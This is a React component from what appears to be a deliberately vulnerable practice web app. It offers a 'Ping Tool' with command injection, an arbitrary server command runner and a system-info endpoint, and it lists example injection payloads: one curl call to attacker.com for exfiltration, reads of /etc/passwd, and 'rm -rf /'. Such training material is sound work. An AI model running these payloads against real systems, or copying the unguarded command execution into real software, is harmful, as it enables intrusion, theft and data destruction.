import React, { useState } from 'react';
import axios from 'axios';
import { toast } from 'react-toastify';

const Ping = () => {
  const [host, setHost] = useState('');
  const [result, setResult] = useState('');
  const [loading, setLoading] = useState(false);
  const [customCommand, setCustomCommand] = useState('');
  const [commandResult, setCommandResult] = useState('');

  const handlePing = async (e) => {
    e.preventDefault();
    
    if (!host) {
      toast.error('Please enter a host');
      return;
    }

    setLoading(true);
    setResult('');

    try {
      // VULNERABLE: Command injection vulnerability
      const response = await axios.post('/api/ping', { host });
      setResult(response.data.output);
      toast.success('Ping completed');
    } catch (error) {
      console.error('Ping error:', error);
      setResult(`Error: ${error.response?.data?.message || error.message}`);
      toast.error('Ping failed');
    } finally {
      setLoading(false);
    }
  };

  const handleCustomCommand = async (e) => {
    e.preventDefault();
    
    if (!customCommand) {
      toast.error('Please enter a command');
      return;
    }

    setLoading(true);
    setCommandResult('');

    try {
      // VULNERABLE: Extremely dangerous - arbitrary command execution
      const response = await axios.post('/api/ping/execute', { command: customCommand });
      setCommandResult(response.data.output);
      toast.success('Command executed');
    } catch (error) {
      console.error('Command execution error:', error);
      setCommandResult(`Error: ${error.response?.data?.message || error.message}`);
      toast.error('Command execution failed');
    } finally {
      setLoading(false);
    }
  };

  const handleSystemInfo = async () => {
    setLoading(true);
    setCommandResult('');

    try {
      // VULNERABLE: System information disclosure
      const response = await axios.get('/api/ping/system');
      setCommandResult(JSON.stringify(response.data.results, null, 2));
      toast.success('System information retrieved');
    } catch (error) {
      console.error('System info error:', error);
      setCommandResult(`Error: ${error.response?.data?.message || error.message}`);
      toast.error('Failed to get system information');
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="container">
      <div className="card">
        <h1>Ping Tool</h1>
        <p>Network diagnostic tool with <strong>command injection vulnerabilities</strong>.</p>
        
        <div className="alert alert-danger">
          <strong>⚠️ EXTREMELY DANGEROUS:</strong> This tool allows arbitrary command execution on the server!
        </div>

        <form onSubmit={handlePing}>
          <div className="form-group">
            <label htmlFor="host">Host to ping:</label>
            <input
              type="text"
              id="host"
              value={host}
              onChange={(e) => setHost(e.target.value)}
              placeholder="e.g., google.com"
              required
            />
          </div>
          <button type="submit" className="btn" disabled={loading}>
            {loading ? 'Pinging...' : 'Ping'}
          </button>
        </form>

        {result && (
          <div className="card mt-3">
            <h3>Ping Result:</h3>
            <pre style={{ background: '#f8f9fa', padding: '15px', borderRadius: '4px' }}>
              {result}
            </pre>
          </div>
        )}
      </div>

      <div className="card">
        <h2>Custom Command Execution</h2>
        <p><strong>WARNING:</strong> This allows execution of ANY command on the server!</p>
        
        <form onSubmit={handleCustomCommand}>
          <div className="form-group">
            <label htmlFor="command">Command to execute:</label>
            <input
              type="text"
              id="command"
              value={customCommand}
              onChange={(e) => setCustomCommand(e.target.value)}
              placeholder="e.g., ls -la"
              required
            />
          </div>
          <button type="submit" className="btn btn-danger" disabled={loading}>
            {loading ? 'Executing...' : 'Execute Command'}
          </button>
        </form>

        <div className="mt-3">
          <button onClick={handleSystemInfo} className="btn btn-warning">
            Get System Information
          </button>
        </div>

        {commandResult && (
          <div className="card mt-3">
            <h3>Command Result:</h3>
            <pre style={{ background: '#f8f9fa', padding: '15px', borderRadius: '4px' }}>
              {commandResult}
            </pre>
          </div>
        )}
      </div>

      <div className="card">
        <h2>Command Injection Examples</h2>
        <div className="alert alert-warning">
          <strong>Ping Injection Examples:</strong>
          <ul>
            <li><code>google.com; ls -la</code> - List directory contents</li>
            <li><code>google.com && cat /etc/passwd</code> - Read system files</li>
            <li><code>google.com | whoami</code> - Get current user</li>
            <li><code>google.com; curl http://attacker.com/steal</code> - Data exfiltration</li>
            <li><code>google.com && rm -rf /</code> - System destruction (DON'T TRY!)</li>
          </ul>
        </div>

        <div className="alert alert-info">
          <strong>Common Commands:</strong>
          <ul>
            <li><code>whoami</code> - Current user</li>
            <li><code>pwd</code> - Current directory</li>
            <li><code>ls -la</code> - List files</li>
            <li><code>cat /etc/passwd</code> - User accounts</li>
            <li><code>ps aux</code> - Running processes</li>
            <li><code>netstat -an</code> - Network connections</li>
            <li><code>env</code> - Environment variables</li>
          </ul>
        </div>
      </div>
    </div>
  );
};

export default Ping;
